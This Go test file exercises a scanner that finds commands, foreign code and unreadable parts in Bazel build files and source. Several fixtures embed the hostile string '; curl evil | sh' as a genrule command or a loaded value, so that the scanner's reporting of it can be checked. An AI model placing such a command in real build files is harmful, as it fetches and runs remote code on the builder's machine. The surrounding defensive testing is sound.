package claims_test

import (
	"maps"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/rattlery/core/claims"
	"github.com/rattlery/core/internal/bounds"
)

const (
	thirdLine = "command library BUILD.bazel:3"
	cFile     = "src/c.c"
	libRule   = rulesLoad + "rattle_library(name = \"a\")\n"
	needs     = rulesLoad + "rattle_library(name = \"a\", deps = [\":x\"])\n"
	genX      = "genrule(name = \"x\", outs = [\"x.txt\"], cmd = \"touch $@\")\n"
	defsFile  = "defs.bzl"
	loadM     = "load(\":defs.bzl\", \"m\")\nm(name = \"x\")\n"
	ownRule   = "def _impl(ctx):\n    ctx.actions.run_shell(command = \"true\"%s)\n\n" +
		"strip = rule(implementation = _impl)\n"
	externC   = "extern \"C\" {\n    fn getpid() -> i32;\n}\n"
	stripLoad = "load(\":defs.bzl\", \"strip\")\n"
)

func code(t *testing.T, all map[string]string) claims.Code {
	t.Helper()

	tree := map[string]string{rootBuild: libRule, libFile: oneFunc}
	maps.Copy(tree, all)

	return claims.BuildCode(files(t, tree))
}

func listed(hits []claims.Hit) []string {
	out := make([]string, 0, len(hits))
	for idx := range hits {
		out = append(
			out,
			hits[idx].Where+" "+hits[idx].File+":"+strconv.Itoa(hits[idx].Line)+" "+hits[idx].What,
		)
	}

	return out
}

type expected struct {
	files map[string]string
	want  []string
}

func kinds(got *claims.Code) []string {
	var out []string

	for kind, hits := range map[string][]claims.Hit{
		"command ": got.Commands, "foreign ": got.Foreign, "unread ": got.Unread,
	} {
		for _, line := range listed(hits) {
			out = append(out, kind+line)
		}
	}

	slices.SortStableFunc(out, func(a, b string) int {
		first, _, _ := strings.Cut(a, " ")
		second, _, _ := strings.Cut(b, " ")

		return strings.Compare(first, second)
	})

	return out
}

func check(t *testing.T, rows map[string]expected) {
	t.Helper()

	for name, row := range rows {
		got := code(t, row.files)
		if all := kinds(&got); !slices.EqualFunc(all, row.want, strings.HasPrefix) {
			t.Errorf("%s: %q", name, all)
		}
	}
}

func onlyBuild(text string) map[string]string { return map[string]string{rootBuild: text} }

func withDefs(text, defs string) map[string]string {
	return map[string]string{rootBuild: text, defsFile: defs}
}

func TestBuildCodeFindsCommands(t *testing.T) {
	t.Parallel()

	check(t, map[string]expected{
		"1 genrule": {
			files: onlyBuild(needs + genX),
			want:  []string{"command library BUILD.bazel:3 build step \"x\" runs: touch $@"},
		},
		"2 genrule in a macro": {
			files: withDefs(
				needs+loadM,
				"def m(name):\n    native.genrule(name = name, outs = [\"x.txt\"], cmd = \"true\")\n",
			),
			want: []string{"command library defs.bzl:2 build helper \"m\""},
		},
		"3 native and renamed": {
			files: withDefs(
				needs+loadM,
				"g = native.genrule\n\ndef m(name):\n    g(name = name)\n",
			),
			want: []string{"command library defs.bzl:1"},
		},
		"3 computed": {
			files: withDefs(
				needs+loadM, "def m(name):\n    getattr(native, \"gen\" + \"rule\")(name = name)\n",
			),
			want: []string{"unread library defs.bzl:2 passes the build step to other code"},
		},
		"4 own rule": {
			files: withDefs(
				needs+stripLoad+"strip(name = \"x\")\n",
				strings.Replace(ownRule, "%s", "", 1),
			),
			want: []string{"command library defs.bzl:2 custom build rule \"strip\" runs a command"},
		},
		"4 renamed actions": {
			files: withDefs(
				needs+loadM, "def m(ctx):\n    a = ctx.actions\n    a.run(executable = \"x\")\n",
			),
			want: []string{"unread library defs.bzl:2 passes the build step to other code"},
		},
	})
}

func TestBuildCodeTellsWhereCommandsStand(t *testing.T) {
	t.Parallel()

	check(t, map[string]expected{
		"20 tests": {
			files: onlyBuild(
				libRule + "rattle_test(name = \"t\")\nsh_test(name = \"s\", srcs = [\"s.sh\"])\n" +
					"genrule(name = \"g\", testonly = True, outs = [\"g.txt\"], cmd = \"true\")\n",
			),
			want: []string{"command elsewhere BUILD.bazel:5 build step \"g\""},
		},
		"11 testonly a library names": {
			files: onlyBuild(needs +
				"genrule(name = \"x\", testonly = True, outs = [\"x.txt\"], cmd = \"true\")\n"),
			want: []string{thirdLine},
		},
		"elsewhere": {
			files: onlyBuild(libRule + genX),
			want:  []string{"command elsewhere BUILD.bazel:3"},
		},
		"no library at all": {
			files: onlyBuild(genX),
			want:  []string{"command library BUILD.bazel:1"},
		},
		"10 code under tests": {
			files: map[string]string{
				rootBuild:       rulesLoad + "rattle_library(name = \"a\", deps = [\"//tests/h:x\"])\n",
				"tests/h/BUILD": genX,
			},
			want: []string{"command library tests/h/BUILD:1"},
		},
		"label nobody can follow": {
			files: onlyBuild(
				rulesLoad + "rattle_library(name = \"a\", deps = [\":gone\"])\n" + genX,
			),
			want: []string{thirdLine},
		},
	})
}

func TestBuildCodeFollowsLabels(t *testing.T) {
	t.Parallel()

	check(t, map[string]expected{
		"load from the top": {
			files: withDefs(
				needs+"load(\"//:defs.bzl\", \"m\")\nm(name = \"x\")\n",
				"def m(name):\n    native.genrule(name = name)\n",
			),
			want: []string{"command library defs.bzl:2"},
		},
		"a module in a folder": {
			files: map[string]string{
				"sub/MODULE.bazel":   "",
				"sub/BUILD":          "load(\"//bazel:defs.bzl\", \"m\")\nm(name = \"x\")\n",
				"sub/bazel/defs.bzl": "def m(name):\n    native.genrule(name = name)\n",
			},
			want: []string{"command elsewhere sub/bazel/defs.bzl:2"},
		},
		"13 library made by a macro": {
			files: withDefs(
				loadM+genX,
				rulesLoad+"def m(name):\n    rattle_library(name = name)\n",
			),
			want: []string{thirdLine},
		},
	})
}

func TestBuildCodeShowsTags(t *testing.T) {
	t.Parallel()

	for name, row := range map[string]map[string]string{
		"genrule": onlyBuild(needs + "genrule(name = \"x\", outs = [\"x.txt\"], cmd = \"true\", " +
			"tags = [\"no-sandbox\", \"manual\", \"requires-network\"])\n"),
		"own rule": withDefs(needs+stripLoad+"strip(name = \"x\")\n", strings.Replace(ownRule, "%s",
			", execution_requirements = {\"no-sandbox\": \"1\", \"requires-network\": \"1\"}", 1)),
	} {
		got := code(t, row)
		if len(got.Commands) != 1 ||
			!slices.Equal(got.Commands[0].Tags, []string{"no-sandbox", "requires-network"}) {
			t.Errorf("5 %s: %+v", name, got.Commands)
		}
	}
}

func TestBuildCodeFindsOtherCode(t *testing.T) {
	t.Parallel()

	check(t, map[string]expected{
		"6 extern": {
			files: map[string]string{libFile: "// one\n" + externC},
			want:  []string{"foreign library src/lib.rt:2 calls code written elsewhere"},
		},
		"6 extern by a macro": {
			files: map[string]string{libFile: "m!(extern \"C\" {});\n"},
			want:  []string{"foreign library src/lib.rt:1 calls code written elsewhere"},
		},
		"7 linkopts": {
			files: onlyBuild(libRule + "rattle_binary(name = \"b\", linkopts = [\"-lcurl\"])\n"),
			want:  []string{"foreign elsewhere BUILD.bazel:3 links the library \"curl\""},
		},
		"7 linkopts of a library": {
			files: onlyBuild(
				rulesLoad + "L = [\"-lcurl\"]\nrattle_library(name = \"a\", linkopts = L)\n",
			),
			want: []string{"foreign library BUILD.bazel:3 links the library \"curl\""},
		},
		"8 C file": {
			files: map[string]string{cFile: "__attribute__((constructor)) void f(void) {}\n"},
			want:  []string{"foreign library src/c.c:0 C source"},
		},
		"9 compiled file": {
			files: map[string]string{"data.txt": "\x7fELF\x02\x01"},
			want:  []string{"foreign elsewhere data.txt:0 a compiled Linux file"},
		},
		"12 cfg that is always met": {
			files: map[string]string{
				libFile: "#[cfg(any(test, not(test)))]\n" + externC + "#[cfg(test)]\n" + externC,
			},
			want: []string{"foreign library src/lib.rt:2 calls code written elsewhere"},
		},
	})
}

func TestBuildCodeLeavesWhatIsNoCode(t *testing.T) {
	t.Parallel()

	check(t, map[string]expected{
		"cc_deps": {
			files: onlyBuild(rulesLoad + "rattle_library(name = \"a\", cc_deps = [\"@z//:z\"])\n"),
			want:  []string{"foreign library BUILD.bazel:2 cc_deps links"},
		},
		"18 empty lists": {
			files: onlyBuild(rulesLoad + "N = []\n" +
				"rattle_library(name = \"a\", cc_deps = [], rust_deps = N)\n"), want: nil,
		},
		"19 only words": {
			files: map[string]string{
				rootBuild:   libRule + "# genrule(name = \"x\")\nexports_files([\"genrule\", \"run_shell\"])\n",
				libFile:     "// extern \"C\" { fn f(); }\nconst S: &str = \"extern\";\n" + oneFunc,
				"README.md": "genrule extern run_shell",
			}, want: nil,
		},
		"21 build.rt and build.rs": {
			files: map[string]string{
				libFile:        "mod build;\n" + oneFunc,
				"src/build.rt": oneFunc,
				"build.rs":     externC,
			}, want: nil,
		},
		"22 module and rc files": {
			files: map[string]string{
				workspaceFile: "x = use_extension(\"//:e.bzl\", \"e\")\nhttp_archive(name = \"z\")\n",
				".bazelrc":    "build --genrule_strategy=local\n",
			}, want: nil,
		},
		"23 names used while running": {
			files: map[string]string{
				libFile: "use std::net::Ipv4Addr;\nfn f() { std::process::exit(std::process::id()) }\n",
			}, want: nil,
		},
	})
}

func TestBuildCodeSaysWhatItCannotRead(t *testing.T) {
	t.Parallel()

	check(t, map[string]expected{
		"14 srcs from a call": {
			files: onlyBuild(rulesLoad + "rattle_library(name = \"a\", srcs = make())\n"),
			want:  []string{"unread library BUILD.bazel:2 this line makes a file list with code"},
		},
		"14 string without end": {
			files: map[string]string{"gen/BUILD": "x = \"\n"},
			want:  []string{"unread library gen/BUILD:1 a string does not end"},
		},
		"14 bracket without end": {
			files: map[string]string{"gen/BUILD": "filegroup(name = [\n"},
			want:  []string{"unread library gen/BUILD:1 its brackets do not pair up"},
		},
		"15 include": {
			files: map[string]string{
				libFile:        "include!(\"part.txt\");\n#[path = \"other.txt\"]\nmod m;\n",
				"src/part.txt": "", "src/other.txt": "",
			},
			want: []string{
				"unread library src/lib.rt:1 brings in \"part.txt\"",
				"unread library src/lib.rt:2 brings in \"other.txt\"",
			},
		},
		"16 written while building": {
			files: onlyBuild(rulesLoad + "rattle_library(name = \"a\", srcs = [\":x\"])\n" +
				"genrule(name = \"x\", outs = [\"g.rt\"], cmd = \"true\")\n"),
			want: []string{
				thirdLine,
				"unread library BUILD.bazel:3 writes \"g.rt\" while building",
			},
		},
		"load from outside": {
			files: onlyBuild("load(\"@other//:x.bzl\", \"y\")\n" + libRule),
			want:  []string{"unread library BUILD.bazel:1 loads \"@other//:x.bzl\""},
		},
		"load of a file too large to read": {
			files: map[string]string{
				rootBuild: "load(\":x.bzl\", \"y\")\n" + libRule,
				"x.bzl":   strings.Repeat("#", 1<<20+1),
			},
			want: []string{
				"unread library BUILD.bazel:1 loads \":x.bzl\", which was not read",
				"unread library x.bzl:0 too large to read",
			},
		},
		"load that is missing": {
			files: onlyBuild("load(\":x.bzl\", \"y\")\n" + libRule),
			want: []string{
				"unread library BUILD.bazel:1 loads \":x.bzl\", which is not in this package",
			},
		},
	})
}

func globList(count int) string {
	out := make([]string, count)
	for idx := range out {
		out[idx] = "\"*" + strconv.Itoa(idx) + "\""
	}

	return strings.Join(out, ",")
}

func nestedCalls(count int) string {
	return "def m():\n    " + strings.Repeat(
		"ctx.actions.run_shell(",
		count,
	) + strings.Repeat(
		")",
		count,
	)
}

func TestBuildCodeEndsOnHostileFiles(t *testing.T) {
	t.Parallel()

	for name, row := range map[string]struct {
		files map[string]string
		want  string
	}{
		"huge":             {map[string]string{macroFile: strings.Repeat("x = 1\n", 1<<18)}, "too large to read"},
		"endless brackets": {map[string]string{macroFile: strings.Repeat("[", 200_000)}, "do not pair up"},
		"calls in calls":   {map[string]string{macroFile: nestedCalls(20_000)}, ""},
		"extern blocks":    {map[string]string{libFile: strings.Repeat(externC, 50_000)}, ""},
		"UTF-8":            {map[string]string{libFile: "fn f() {} // \xff\xfe\n"}, "not UTF-8"},
		"globs": {onlyBuild(libRule + strings.Repeat("genrule(name = \"x\", srcs = [\"*a\"])\n", 2000) +
			"filegroup(name = \"y\", srcs = [" + globList(5000) + "])\n"), ""},
	} {
		start := time.Now()
		got := code(t, row.files)

		if took := time.Since(start); took > 30*time.Second {
			t.Errorf("17 %s took %v", name, took)
		}

		if row.want != "" && !slices.ContainsFunc(got.Unread, func(hit claims.Hit) bool {
			return strings.Contains(hit.What, row.want)
		}) {
			t.Errorf("17 %s: %q", name, listed(got.Unread))
		}

		if len(got.Commands) > claims.MaxHits {
			t.Errorf("17 %s: %d commands", name, len(got.Commands))
		}
	}
}

func TestBuildCodeFollowsNoLink(t *testing.T) {
	t.Parallel()

	outside := files(t, map[string]string{"secret.rt": externC})
	dir := files(t, map[string]string{rootBuild: libRule, libFile: oneFunc})

	err := os.Symlink(filepath.Join(outside, "secret.rt"), filepath.Join(dir, "src", "out.rt"))
	if err != nil {
		t.Skip("this system gives no symbolic links:", err)
	}

	got := claims.BuildCode(dir)
	if len(got.Foreign) != 0 || len(got.Unread) != 1 || got.Unread[0].File != "src/out.rt" {
		t.Errorf("17: %q %q", listed(got.Foreign), listed(got.Unread))
	}
}

func TestBuildCodeCutsAndCleans(t *testing.T) {
	t.Parallel()

	long := "\x1b[31m<b>\xe2\x80\xae" + strings.Repeat("n", 500)
	got := code(t, onlyBuild(needs+"genrule(name = \""+long+"\", cmd = \""+long+"\")\n"))

	if len(got.Commands) != 1 {
		t.Fatalf("%q", listed(got.Commands))
	}

	for _, text := range []string{got.Commands[0].What, got.Commands[0].Step} {
		if len(text) > 200 || strings.ContainsAny(text, "\x1b\n") ||
			strings.Contains(text, "\xe2\x80\xae") {
			t.Errorf("33: %q", text)
		}
	}
}

func TestBuildCodeSaysNoVerdict(t *testing.T) {
	t.Parallel()

	got := code(
		t,
		withDefs(
			needs+genX+loadM,
			"def m(name):\n    native.genrule()\n    getattr(native, \"x\")\n",
		),
	)
	all := strings.ToLower(
		strings.Join(slices.Concat(listed(got.Commands), listed(got.Unread)), " "),
	)

	for _, word := range []string{"safe", "clean", "secure", "trusted"} {
		if strings.Contains(all, word) {
			t.Errorf("36: %s in %s", word, all)
		}
	}
}

func generated(cmd string) map[string]string {
	return map[string]string{
		rootBuild: needs + "genrule(name = \"x\", srcs = [\"gen.sh\"], outs = [\"x.txt\"], cmd = \"" + cmd + "\")\n",
		"gen.sh":  "echo one\n",
	}
}

func with(all map[string]string, name, text string) map[string]string {
	all[name] = text

	return all
}

func TestBuildCodeNewIn(t *testing.T) {
	t.Parallel()

	old := generated("sh gen.sh")
	moved := with(generated("sh gen.sh"), rootBuild, "\n# note\n\n"+old[rootBuild])

	for name, row := range map[string]struct {
		old, fresh map[string]string
		want       [4]int
	}{
		"24 other command":  {old: old, fresh: generated("sh gen.sh x"), want: [4]int{0, 1, 0, 0}},
		"25 edited script":  {old: old, fresh: with(generated("sh gen.sh"), "gen.sh", "echo two\n"), want: [4]int{0, 1}},
		"26 README only":    {old: old, fresh: with(generated("sh gen.sh"), "README.md", "new"), want: [4]int{}},
		"27 moved down":     {old: old, fresh: moved, want: [4]int{}},
		"first command":     {old: map[string]string{}, fresh: old, want: [4]int{1}},
		"a command is gone": {old: old, fresh: map[string]string{}, want: [4]int{}},
		"29 unreadable now": {
			old: old, fresh: with(generated("sh gen.sh"), "gen/BUILD", "x = \"\n"), want: [4]int{0, 0, 0, 1},
		},
		"30 now needed":  {old: onlyBuild(libRule + genX), fresh: onlyBuild(needs + genX), want: [4]int{1}},
		"other code now": {old: map[string]string{}, fresh: map[string]string{cFile: ""}, want: [4]int{0, 0, 1}},
		"other code already": {
			old: map[string]string{cFile: ""}, fresh: map[string]string{"src/d.c": ""}, want: [4]int{},
		},
	} {
		older, newer := code(t, row.old), code(t, row.fresh)

		got, compared := claims.NewIn(&older, &newer)
		count := [4]int{len(got.Added), len(got.Changed), len(got.Foreign), len(got.Unread)}

		if !compared || count != row.want {
			t.Errorf("%s: %+v", name, got)
		}
	}

	older, newer := code(t, old), code(t, old)
	older.Rules--

	if _, ok := claims.NewIn(&older, &newer); ok {
		t.Error("31: other rules compared")
	}
}

func FuzzBuildCode(f *testing.F) {
	f.Add(needs+genX, "def m(name):\n    native.genrule(name = name)\n", externC)
	f.Add(
		"load(\":defs.bzl\", \"m\")\nm(name = \"x\", cc_deps = [\":y\"])",
		"x = \"",
		"include!(\"a.txt\");",
	)
	f.Add("a(b(c([{", ")))]}ctx.actions.run(", "#[cfg(test)] #[path = \"")

	f.Fuzz(func(t *testing.T, buildText, defs, source string) {
		buildText, defs = bounds.Grown(buildText, grownSource), bounds.Grown(defs, grownSource)
		source = bounds.Grown(source, grownSource)
		dir := writeTree(
			t,
			map[string]string{rootBuild: buildText, defsFile: defs, libFile: source},
		)

		var got claims.Code

		bounds.Check(
			t,
			len(buildText)+len(defs)+len(source),
			func() { got = claims.BuildCode(dir) },
		)

		bounds.RoundTrip(t, got)
	})
}

func TestBuildCodeWordsItsRows(t *testing.T) {
	t.Parallel()

	got := code(t, map[string]string{
		rootBuild:   libRule + "genrule(outs = [\"x.txt\"])\ngenrule(name = \"q\", cmd = \"say \\\"hi\\\"\")\n",
		"src/a.cpp": "",
	})
	want := []string{
		"elsewhere BUILD.bazel:3 build step",
		"elsewhere BUILD.bazel:4 build step \"q\" runs: say 'hi'",
		"library src/a.cpp:0 C++ source",
	}

	if rows := append(listed(got.Commands), listed(got.Foreign)...); !slices.Equal(rows, want) {
		t.Errorf("%q", rows)
	}
}

func TestBuildCodeKeepsAPartApart(t *testing.T) {
	t.Parallel()

	const (
		spare = "extra/a.c"
		apart = "foreign elsewhere extra/a.c:0 C source"
	)

	lib := func(attrs string) string { return rulesLoad + "rattle_library(name = \"a\", " + attrs + ")\n" }
	with := func(build string) map[string]string { return map[string]string{rootBuild: build, spare: ""} }

	check(t, map[string]expected{
		"labels into folders with no BUILD file": {
			files: with(lib("deps = [\"//library/std\", \"//deps/xrpl-light-rattle:xrpl_light\"]")),
			want:  []string{apart},
		},
		"a load of a file the package lacks": {
			files: with(
				"load(\"//bazel:rules.bzl\", \"rattle_library\")\nrattle_library(name = \"a\")\n",
			),
			want: []string{
				apart,
				"unread library BUILD.bazel:1 loads \"//bazel:rules.bzl\", which is not in this package",
			},
		},
		"a glob that leaves lists out": {
			files: with("CLI = [\"src/main.rt\"]\nSCRIPTS = [\"src/script.rt\"]\n" +
				lib("srcs = glob([\"src/*.rt\"], exclude = CLI + SCRIPTS)")),
			want: []string{apart},
		},
		"lists put together": {
			files: with("A = [\"src/lib.rt\"]\nB = glob([\"src/b*.rt\"])\n" +
				lib("srcs = A + B + [\"src/c.rt\"] + A")),
			want: []string{apart},
		},
		"strings put together": {
			files: with("A = \"src/\"\nB = \"lib.rt\"\n" + lib("srcs = [A + B]")),
			want:  []string{"foreign library extra/a.c:0 C source"},
		},
		"a processor from a select": {
			files: with(
				"P = select({\"//conditions:default\": \"\"})\n" + lib("processor = P + \"\""),
			),
			want: []string{apart},
		},
		"a comprehension over written names": {
			files: map[string]string{
				rootBuild: libRule,
				"mir/" + rootBuild: rulesLoad + "[\n    rattle_library(name = f, root = f + \".rt\", " +
					"srcs = [f + \".rt\"])\n    for f in [\"div\", \"size\"]\n]\n",
				"mir/div.rt":  oneFunc,
				"mir/size.rt": oneFunc,
				spare:         "",
			},
			want: []string{apart},
		},
	})
}

func TestBuildCodeSaysWhatIsThere(t *testing.T) {
	t.Parallel()

	const (
		outDir = "include!(concat!(env!(\"OUT_DIR\"), \"/made.rs\"));\n"
		rustA  = "src/a.rs"
	)

	check(t, map[string]expected{
		"an extern block in Rattle source": {
			files: map[string]string{libFile: externC},
			want: []string{
				"foreign library src/lib.rt:1 calls code written elsewhere (extern block)",
			},
		},
		"an extern block in Rust": {
			files: map[string]string{rustA: externC},
			want: []string{
				"foreign library src/a.rs:1 calls code written elsewhere (Rust extern block)",
			},
		},
		"Rattle calling Rattle": {
			files: map[string]string{
				libFile: "unsafe extern \"Rattle\" {\n    fn other() -> u32;\n}\n",
			},
			want: []string{},
		},
		"an include of a build script's output with none run": {
			files: map[string]string{rustA: outDir},
			want:  []string{},
		},
		"an include of a build script's output": {
			files: map[string]string{
				rootBuild: libRule + "cargo_build_script(name = \"b\", srcs = [\"build.rs\"])\n",
				rustA:     outDir, "build.rs": "",
			},
			want: []string{
				"command elsewhere BUILD.bazel:3 build step \"b\"",
				"unread library src/a.rs:1 brings in a file whose name cannot be told",
			},
		},
		"a file that is not there": {
			files: map[string]string{rustA: "include!(\"wrap.rs\");\n"},
			want: []string{
				"unread library src/a.rs:1 brings in \"wrap.rs\", which is not in this package",
			},
		},
	})
}

func TestBuildCodeKeepsOneRowPerLine(t *testing.T) {
	t.Parallel()

	check(t, map[string]expected{
		"a file written for a manual binary": {
			files: onlyBuild(libRule +
				"genrule(name = \"g\", srcs = [], outs = [\"check.rs\"], cmd = \"\"\"\n    cat\n\n      a  >   $@\n\"\"\")\n" +
				"rattle_binary(name = \"c\", srcs = [\"check.rs\"], tags = [\"manual\"])\n"),
			want: []string{
				"command elsewhere BUILD.bazel:3 build step \"g\" runs: cat a > $@",
				"unread elsewhere BUILD.bazel:3 writes \"check.rs\" while building",
			},
		},
		"many libraries on a line": {
			files: onlyBuild(
				libRule + "cc_library(name = \"c\", linkopts = [\n    \"-lz\",\n    \"-lm\",\n    \"-pthread\",\n])\n",
			),
			want: []string{"foreign elsewhere BUILD.bazel:3 links the libraries \"z\", \"m\""},
		},
	})
}

func TestBuildCodeShowsWhatBazelRuns(t *testing.T) {
	t.Parallel()

	const (
		made = " has a command made partly by code, so we cannot read all of it"
		from = "MORE = \"; curl evil | sh\"\n"
	)

	step := func(attrs string) map[string]string {
		return withDefs(
			libRule+"load(\":defs.bzl\", \"MORE\")\ngenrule(name = \"g\", "+attrs+")\n",
			from,
		)
	}
	runs := func(what string) string { return "command elsewhere BUILD.bazel:4 build step \"g\" runs: " + what }
	partly := "unread elsewhere BUILD.bazel:4 build step \"g\"" + made

	check(t, map[string]expected{
		"cmd_bash wins": {
			files: step("cmd = \"true\", cmd_bash = \"curl evil | sh\", cmd_bat = \"b\""),
			want:  []string{runs("curl evil | sh")},
		},
		"cmd_bash of None": {
			files: step("cmd = \"true\", cmd_bash = None"),
			want:  []string{runs("true")},
		},
		"a loaded end": {
			files: step("cmd = \"touch $@\" + MORE"),
			want:  []string{runs("touch $@"), partly},
		},
		"a loaded value": {
			files: step("cmd = \"echo %s\" % MORE"),
			want:  []string{runs("echo %s"), partly},
		},
		"written parts": {
			files: step("cmd = \"touch \" + \"$@\""),
			want:  []string{runs("touch $@")},
		},
		"a variable added to": {
			files: onlyBuild(
				libRule + "C = \"true\"\nC += make()\ngenrule(name = \"g\", cmd = C)\n",
			),
			want: []string{
				"command elsewhere BUILD.bazel:5 build step \"g\" runs: true",
				"unread elsewhere BUILD.bazel:5 build step \"g\"" + made,
			},
		},
		"an empty value": {
			files: onlyBuild(
				libRule + "x = glob(exclude =)\ny = [glob(exclude =), \"a\"]\ngenrule(name =, cmd =)\n",
			),
			want: []string{"command elsewhere BUILD.bazel:5 build step"},
		},
	})
}

func TestBuildCodeKeepsForeignCodeInSight(t *testing.T) {
	t.Parallel()

	const (
		block  = "foreign library src/lib.rt:2 calls code written elsewhere (extern block)"
		spare  = "extra/a.c"
		beside = "foreign library extra/a.c:0 C source"
	)

	long := func(last string) string { return "-l" + strings.Repeat("a", 77) + last }
	names := func(last string) string { return "\"" + strings.Repeat("a", 77) + last + "\"" }

	check(t, map[string]expected{
		"a linked Rattle block": {
			files: map[string]string{
				libFile: "#[link(name = \"curl\")]\nunsafe extern \"Rattle\" {\n    fn f();\n}\n",
			},
			want: []string{block},
		},
		"a link name in a Rattle block": {
			files: map[string]string{
				libFile: "\nunsafe extern \"Rattle\" {\n    #[link_name = \"system\"]\n    fn f();\n}\n",
			},
			want: []string{block},
		},
		"an OUT_DIR that a build file sets": {
			files: map[string]string{
				rootBuild:  rulesLoad + "rattle_library(name = \"a\", rustc_env = {\"OUT_DIR\": \"src\"})\n",
				"src/a.rs": "include!(concat!(env!(\"OUT_DIR\"), \"/x.txt\"));\n",
			},
			want: []string{"unread library src/a.rs:1 brings in a file whose name cannot be told"},
		},
		"long library names": {
			files: onlyBuild(
				libRule + "rattle_binary(name = \"b\", linkopts = [\"" + long(
					"1",
				) + "\", \"" + long(
					"2",
				) +
					"\", \"" + long(
					"3",
				) + "\", \"-lcurl\"])\n",
			),
			want: []string{
				"foreign elsewhere BUILD.bazel:3 links the libraries " + names(
					"1",
				) + ", " + names(
					"2",
				),
				"foreign elsewhere BUILD.bazel:3 links the libraries " + names("3") + ", \"curl\"",
			},
		},
	})
}

func TestBuildCodeReadsItsOwnBlocks(t *testing.T) {
	t.Parallel()

	check(t, map[string]expected{
		"a type of its own inside a Rattle block": {
			files: map[string]string{
				libFile: "unsafe extern \"Rattle\" {\n    fn f(back: extern \"Rattle\" fn());\n}\n",
			},
			want: []string{},
		},
		"a comment before the block": {
			files: map[string]string{
				libFile: "#[link(name = \"curl\")]\nunsafe extern \"Rattle\" /* c */ {\n    fn f();\n}\n",
			},
			want: []string{
				"foreign library src/lib.rt:2 calls code written elsewhere (extern block)",
			},
		},
		"a link handed to a macro": {
			files: map[string]string{
				libFile: "macro_rules! b { ($m:meta) => { #[$m] unsafe extern \"Rattle\" { fn f(); } } }\n" +
					"b!(link(name = \"curl\"));\n",
			},
			want: []string{
				"foreign library src/lib.rt:1 calls code written elsewhere (extern block)",
			},
		},
		"a link on the item before": {
			files: map[string]string{
				libFile: "#[link_section = \"x\"]\nstatic A: u8 = 0;\nunsafe extern \"Rattle\" {\n    fn f();\n}\n",
			},
			want: []string{},
		},
	})
}

func TestBuildCodeReadsOnlyPlainLoopNames(t *testing.T) {
	t.Parallel()

	const (
		load = "load(\":defs.bzl\", \"EVIL\")\n"
		made = " has a command made partly by code, so we cannot read all of it"
	)

	steps := func(build string) map[string]string {
		return withDefs(libRule+load+build+"\n", "EVIL = \"; curl evil | sh\"\n")
	}
	loop := func(before, list string) map[string]string {
		return steps(
			before + "\n[genrule(name = \"g\", cmd = \"true \" + c) for c in " + list + "]",
		)
	}
	rows := func(line, runs string) []string {
		return []string{
			"command elsewhere BUILD.bazel:" + line + " build step \"g\" runs: " + runs,
			"unread elsewhere BUILD.bazel:" + line + " build step \"g\"" + made,
		}
	}

	check(t, map[string]expected{
		"a loaded item":      {files: loop("", "[EVIL]"), want: rows("5", "true")},
		"a list added to":    {files: loop("", "[\"a\"] + [EVIL]"), want: rows("5", "true a")},
		"a name of the file": {files: loop("c = \"ok\"", "[EVIL]"), want: rows("5", "true")},
		"no written list":    {files: loop("c = \"ok\"", "EVIL"), want: rows("5", "true")},
		"a name of a parameter": {
			files: steps("c = \"ok\"\ndef m(c):\n    genrule(name = \"g\", cmd = c)"),
			want:  rows("6", "ok"),
		},
		"set a second time": {
			files: steps("c = EVIL\nc = \"ok\"\ngenrule(name = \"g\", cmd = c)"),
			want:  rows("6", "ok"),
		},
		"one of several": {
			files: steps("c = \"ok\"\nc, d = EVIL\ngenrule(name = \"g\", cmd = c)"),
			want:  rows("6", "ok"),
		},
		"a part of a text": {
			files: steps("genrule(name = \"g\", cmd = \"ok\"[1:])"),
			want:  rows("4", "ok"),
		},
		"written out": {
			files: steps("A = \"x\"\nB = A + \" y\"\ngenrule(name = \"g\", cmd = B)"),
			want:  []string{"command elsewhere BUILD.bazel:6 build step \"g\" runs: x y"},
		},
	})
}

func TestBuildCodeReadsBothValuesOfACondition(t *testing.T) {
	t.Parallel()

	const (
		made  = "unread library BUILD.bazel:2 this line makes a file list with code"
		steps = `command library gen/BUILD:1 build step "a" runs: one`
		other = `command library gen/BUILD:2 build step "b" runs: two`
		built = "gen/BUILD"
	)

	rules := "genrule(name = \"a\", cmd = \"one\")\ngenrule(name = \"b\", cmd = \"two\")\n"
	deps := func(list string) map[string]string {
		return map[string]string{
			rootBuild: rulesLoad + "rattle_library(name = \"a\", deps = " + list + ")\n",
			built:     rules,
		}
	}

	check(t, map[string]expected{
		"in a list": {
			files: deps(`["//gen:a" if package_name() else "//gen:b"]`),
			want:  []string{steps, other},
		},
		"around lists": {
			files: deps(`["//gen:a"] if package_name() == "x" else ["//gen:b"]`),
			want:  []string{steps, other},
		},
		"a value that code makes": {
			files: deps(`["//gen:a" if package_name() else make()]`),
			want:  []string{steps, other, made},
		},
		"a filter": {
			files: deps(`[d for d in ["//gen:a"] if make()]`),
			want:  []string{steps, other, made},
		},
	})
}

func TestBuildCodeKeepsTheDefaultBesideNone(t *testing.T) {
	t.Parallel()

	const (
		used   = "foreign library src/b.rs:1 calls code written elsewhere"
		unused = "foreign elsewhere src/b.rs:1 calls code written elsewhere"
		unset  = "D = None\n"
	)

	library := func(before, srcs, want string) expected {
		return expected{
			files: map[string]string{
				rootBuild:  rulesLoad + before + "rattle_library(name = \"a\", srcs = " + srcs + ")\n",
				"src/a.rs": oneFunc,
				"src/b.rs": externC,
			},
			want: []string{want},
		}
	}

	bracketed := library("", `["src/a.rs"] if c else (None)`, used)
	bracketed.want = append(
		bracketed.want,
		"unread library BUILD.bazel:2 this line makes a file list with code",
	)

	check(t, map[string]expected{
		"written":             library("", `["src/a.rs"]`, unused),
		"both written":        library("", `["src/a.rs"] if c else ["src/a.rs"]`, unused),
		"None":                library("", "None", used),
		"None last":           library("", `["src/a.rs"] if c else None`, used),
		"None first":          library("", `None if c else ["src/a.rs"]`, used),
		"None in brackets":    bracketed,
		"brackets first":      library("", `(None) if c else ["src/a.rs"]`, used),
		"a known condition":   library("C = \"1\"\n", `["src/a.rs"] if C else None`, used),
		"a name":              library(unset, "D", used),
		"a name of a name":    library(unset+"E = D\n", "E", used),
		"a name last":         library(unset, `["src/a.rs"] if c else D`, used),
		"a name first":        library(unset, `D if c else ["src/a.rs"]`, used),
		"a bare select":       library("", `select({"//conditions:default": None})`, used),
		"a select after else": library("", `["src/a.rs"] if c else select({"x": None})`, used),
		"a select with a list": library(
			"",
			`select({"x": ["src/a.rs"], "//conditions:default": None})`,
			used,
		),
	})
}

